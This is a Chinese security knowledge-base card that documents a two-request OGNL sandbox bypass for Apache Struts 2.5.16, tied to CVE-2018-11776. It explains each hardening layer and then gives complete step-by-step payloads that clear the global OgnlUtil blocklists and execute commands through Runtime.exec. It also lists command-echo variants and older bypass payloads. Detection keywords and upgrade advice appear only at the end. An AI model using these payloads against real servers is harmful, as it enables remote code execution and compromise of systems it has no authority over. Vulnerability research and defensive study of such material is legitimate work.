---
id: web-java-framework-struts2-2-5-16-ognl-sandbox-attr-valuestack-context-two-request-bypass
title: 'Struts 2.5.16 OGNL 沙箱绕过（CVE-2018-11776 武器化）：#context 被删后改用 #attr[''struts.valueStack''].context 取回上下文，不可变黑名单改用 setExcludedClasses('''')/setExcludedPackageNames('''') 置空，并因 _memberAccess 每请求新建而分两个请求先清全局 OgnlUtil 再 setMemberAccess(DEFAULT_MEMBER_ACCESS) 执行命令'
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-2-5-16-ognl-sandbox-valuestack-context-two-request-bypass
tags:
- java
- struts2
- ognl
- sandbox-bypass
- memberaccess
- expression-injection
- rce
- defense-bypass
- cve-2018-11776
cve:
- CVE-2018-11776
severity: critical
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
affected_versions: 'Struts 2.5.16（2.5.10 起黑名单 Set 不可变、2.5.13 起 #context 被移除；出处称公开 PoC 最高可攻击 2.5.16）'
verification:
  verified_by: V1393
  verified_at: '2026-12-19T20:22:59+08:00'
  notes: '已对照原文及图01-15核对：2.5.13起#context移除改用#attr[''struts.valueStack''].context(AttributeMap含struts.valueStack)、2.5.10后黑名单为UnmodifiableSet致clear()抛UnsupportedOperationException、setter setExcludedClasses('''')/setExcludedPackageNames('''')只换OgnlUtil引用不改当前_memberAccess(id不同)、_memberAccess每请求经createActionContext→setOgnlUtil按全局OgnlUtil重建故需两请求(payload1清全局、payload2新请求setMemberAccess(DEFAULT_MEMBER_ACCESS)执行xcalc)，与原文一致；修正affected_versions被YAML #注释截断的问题(kb set-versions重写并加引号)，并删除正文中出处博客名的泄漏；dedup 3个likely_duplicate已核为更早版本的clear/反射/allowStatic手法，本卡为2.5.16三层加固后的新场景(两请求新payload)保留；未在真实2.5.16靶场实测'
url: /docs/web/java/framework/struts2/web-java-framework-struts2-2-5-16-ognl-sandbox-attr-valuestack-context-two-request-bypass/
draft: false
kb_aliases:
- Struts 2.5.16 OGNL 沙箱绕过
- 2.5.16 沙箱绕过 双 payload
- struts.valueStack context
- attr struts.valueStack 取 context
- setExcludedClasses 置空黑名单
- 不可变 excludedClasses clear 失败
- CVE-2018-11776 2.5.16 payload
---

## 一句话结论

在 Struts 2.5.16 上（CVE-2018-11776 命名空间 OGNL 注入在 2.5–2.5.16 仍生效）厂商的三层加固让旧的 OgnlUtil clear 绕过失效：2.5.13 起 `#context` 全局变量被移除、2.5.10 起 excludedClasses/excludedPackageNames 变成不可变集合；用**两次请求**的 payload 可绕过——请求一用 `#attr['struts.valueStack'].context`（`OgnlValueStack.getContext()`）取回 context map，`#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)` 拿全局 OgnlUtil 单例并调 setter `setExcludedClasses('')`、`setExcludedPackageNames('')` 把它的黑名单字段引用换成空集合；因为 `_memberAccess` 是每个请求在 `createActionContext → OgnlValueStack.setOgnlUtil` 时按全局 OgnlUtil 重建的，再发请求二（新请求）执行 `#context=#attr['struts.valueStack'].context` + `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` + `@java.lang.Runtime@getRuntime().exec(...)` 即可执行任意代码。

## 原理

- **背景（OGNL 沙箱的历代绕过）**：Struts 的 OGNL 执行靠 `_memberAccess`（SecurityMemberAccess）做限制。此前各代绕过（详见既有卡）：2.3.14.1 前 `#_memberAccess['allowStaticMethodAccess']=true` 后 `@java.lang.Runtime@getRuntime().exec(...)`；2.3.14.1–2.3.20 用构造器 `(#p=new java.lang.ProcessBuilder('xcalc')).(#p.start())`；2.3.20–2.3.29 覆写 `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`；2.3.30+/2.5.2+ 经 `#context['com.opensymphony.xwork2.ActionContext.container']` 取 ContainerImpl 再 `getInstance(OgnlUtil@class)` 拿全局 OgnlUtil 单例，对它执行 `excludedClasses.clear()` / `excludedPackageNames.clear()` 清空与 `_memberAccess` 共享的黑名单 Set，再 `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)`。
- **2.5.16 上旧 payload 失效的三点原因**：
  1. **`#context` 被移除**（2.5.13 起）：`#context['...ActionContext.container']`、`#context.setMemberAccess(...)` 里的全局 `context` 变量不再可用。
  2. **黑名单 Set 不可变**（2.5.10 之后）：excludedClasses、excludedPackageNames 变成 `Collections$UnmodifiableSet`，调用 `.clear()` 抛 `UnsupportedOperationException: Method "clear" failed for object [class java.lang.Object, class java.lang.System, ...]`。
  3. **`_memberAccess` 每请求重建**：见下。
- **用 `#attr['struts.valueStack'].context` 替代 `#context`**：`#attr` 是 AttributeMap，内容为请求属性加 `struts.valueStack`（值为 `com.opensymphony.xwork2.ognl.OgnlValueStack@...`）；OgnlValueStack 有 `getContext()`，所以 `#attr['struts.valueStack'].context` 返回与旧 `#context` 等价的 context map，后续 `['com.opensymphony.xwork2.ActionContext.container']` 等取值照旧可用（ContainerImpl → `getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)` 仍是单例，`Scope` 里 `synchronized (context.getContainer()) { if (instance == null) instance = factory.create(context); return instance; }`，返回全局同一对象）。
- **不可变黑名单改用 setter 置空**：OgnlUtil 提供 `setExcludedClasses(...)`、`setExcludedPackageNames(...)` 等 setter；`#ognlUtil.setExcludedClasses('')`、`#ognlUtil.setExcludedPackageNames('')` 把 OgnlUtil 的 excludedClasses/excludedPackageNames 字段**引用**换成新的空集合（OGNL 把空串 '' 转成空集合）。重点：这只替换了 OgnlUtil 自己持有的引用，并没有改当前请求 `_memberAccess` 里那份 Set——断点可见 ognlUtil.excludedClasses 已是空 `[]`，而同一请求的 securityMemberAccess.excludedClasses 仍是包含 ActionContext、Object、System、TypeConverter… 的 UnmodifiableSet。
- **为什么必须分两个请求**：每个请求 `StrutsPrepareAndExecuteFilter.doFilter → prepare.createActionContext(...)` 都会新建 ActionContext/OgnlValueStack；`OgnlValueStack.setOgnlUtil(ognlUtil)`（@Inject）里执行 `securityMemberAccess.setExcludedClasses(ognlUtil.getExcludedClasses()); securityMemberAccess.setExcludedPackageNamePatterns(ognlUtil.getExcludedPackageNamePatterns()); securityMemberAccess.setExcludedPackageNames(ognlUtil.getExcludedPackageNames());`，把全局 OgnlUtil 当时的黑名单复制进新建的 `_memberAccess`（OgnlValueStack 的 `securityMemberAccess` 与 `_memberAccess` 同 id 引用）。因此请求一清空全局 OgnlUtil 后，当前请求的 `_memberAccess` 仍带旧黑名单；**再发一个独立请求**（请求二）会新建 `_memberAccess` 并从已清空的全局 OgnlUtil 复制空黑名单，此时 `#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)` 换成父类 DefaultMemberAccess 后 `@java.lang.Runtime@getRuntime().exec('xcalc')` 即可执行。
- **公开 exp 的对照**：漏洞披露两天后流传的 exp（`#_memberAccess['allowStaticMethodAccess']=true` + `new java.lang.ProcessBuilder(#cmds)` + `ServletActionContext.getResponse().getOutputStream()` + `IOUtils.copy`）在 2.5.16 上不可用（allowStaticMethodAccess 在 2.3.14.1 后已无效、构造器与黑名单在 2.3.20/2.3.30 后被禁）；要打通需换成上述两步 OGNL。

## 触发条件

- 目标为 Struts 2.5.16（出处公开 PoC 最高可攻击到 2.5.16；2.5.10 起黑名单不可变、2.5.13 起 `#context` 被移除），且存在可执行 OGNL 的注入入口（CVE-2018-11776 的 namespace 求值入口；出处演示用 double evaluation 的查询参数）。
- 表达式里能访问 `#attr` 与 `#container`/容器单例，OGNL 未被额外白名单/字符限制掐断引号、点、括号等。
- 攻击者能对同一应用实例连续发两次请求（全局 OgnlUtil 单例的状态会被请求一改掉，需请求二吃生效后的结果）。

## 利用步骤

1. 在 OGNL 注入点先探测：`#attr` 返回 AttributeMap（含 `struts.valueStack=com.opensymphony.xwork2.ognl.OgnlValueStack@...`）；`#attr['struts.valueStack'].context` 能返回 context map，证明 2.5.13+ 的替代路径可用。
2. 发**请求一**（payload1，清全局 OgnlUtil 黑名单）：
   `(#context=#attr['struts.valueStack'].context).(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.setExcludedClasses('')).(#ognlUtil.setExcludedPackageNames(''))`
   —— 不要用 `.excludedClasses.clear()`：2.5.10+ 是不可变 Set，会抛 UnsupportedOperationException。
3. 发**请求二**（payload2，独立新请求，`_memberAccess` 已按清空后的全局 OgnlUtil 重建）：
   `(#context=#attr['struts.valueStack'].context).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)).(@java.lang.Runtime@getRuntime().exec('xcalc'))`
4. 需要回显时把 `Runtime.exec` 换成 `ProcessBuilder(#cmds)` + `@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()` + `@org.apache.commons.io.IOUtils@copy(#process.getInputStream(), #ros)`；或写文件 / 带外确认。
5. 验证：页面弹出计算器（断点里 `java.lang.UNIXProcess@...`），或响应中出现命令输出。

## PoC

```text
# payload 1（请求一）：用 #attr['struts.valueStack'].context 取回上下文，setter 置空全局 OgnlUtil 的黑名单引用
(#context=#attr['struts.valueStack'].context).(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.setExcludedClasses('')).(#ognlUtil.setExcludedPackageNames(''))

# payload 2（请求二，必须是新的独立请求）：新 _memberAccess 已按清空后的全局 OgnlUtil 重建，换成 DEFAULT_MEMBER_ACCESS 后执行
(#context=#attr['struts.valueStack'].context).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)).(@java.lang.Runtime@getRuntime().exec('xcalc'))

# 对照：2.5.16 上直接 .clear() 的旧写法会失败（不可变 Set）
# UnsupportedOperationException: Method "clear" failed for object [class java.lang.Object, class java.lang.System, ...]
```

## 变体与关联

- 关联：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]（前传：2.3.20–2.3.29 DEFAULT_MEMBER_ACCESS 覆写、2.3.30+/2.5.2+ OgnlUtil 单例 clear 黑名单、S2-005/2.3.14.1 等历代绕过）、[[web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce]]（CVE-2018-11776 的 OGNL 注入入口，本卡是其 2.5.16 沙箱绕过的武器化步骤）、[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]（旧 OgnlUtil clear 路径）、[[web-java-framework-struts2-s2-059-uibean-id-double-ognl-rce]]、[[web-java-framework-struts2-s2-005-memberaccess-allowstatic-bypass]]、[[web-java-framework-struts2-allowstaticmethodaccess-final-reflection-bypass]]。
- 变体：payload2 的 `Runtime.exec` 可换 ProcessBuilder + IOUtils.copy 回显；取 context 也可写成 `#request['struts.valueStack'].context`（值栈在 request 属性里）；`('')` 置空也可换成显式空集合/清空后新 set 的其他写法。
- 边界：两个 payload 必须分两个请求发送（`_memberAccess` 每请求重建，同一请求内 `setExcludedClasses('')` 不改当前 `_memberAccess`）；2.5.17+/2.3.35+ 已修 S2-057 入口；需 OGNL 能访问 `#attr`；出处未实测真实 Struts 2.5.16 靶场攻击面（用查询参数双求值演示），PoC 可信度来自出处随附的完整 PoC。

## 检测与防御

- 检测：请求中出现 `struts.valueStack`、`#attr`、`setExcludedClasses`、`setExcludedPackageNames`、`DEFAULT_MEMBER_ACCESS`、`setMemberAccess`、`OgnlUtil`、`ActionContext.container` 等 OGNL 特征串（含百分号编码形式）；同一来源短时间对同一路径连发两条带上述特征的请求（两步 payload 的典型行为）。
- 防御：升级 Struts 2.5.17+/2.3.35+ 修复 S2-057；消除 OGNL 注入入口（namespace 写死、关闭 alwaysSelectFullNamespace、结果解析 parse=false）；网关/WAF 拦截 `#attr`、`struts.valueStack`、`OgnlUtil`、`DEFAULT_MEMBER_ACCESS` 等关键字；开启 RASP 监控 OGNL 求值调用栈。
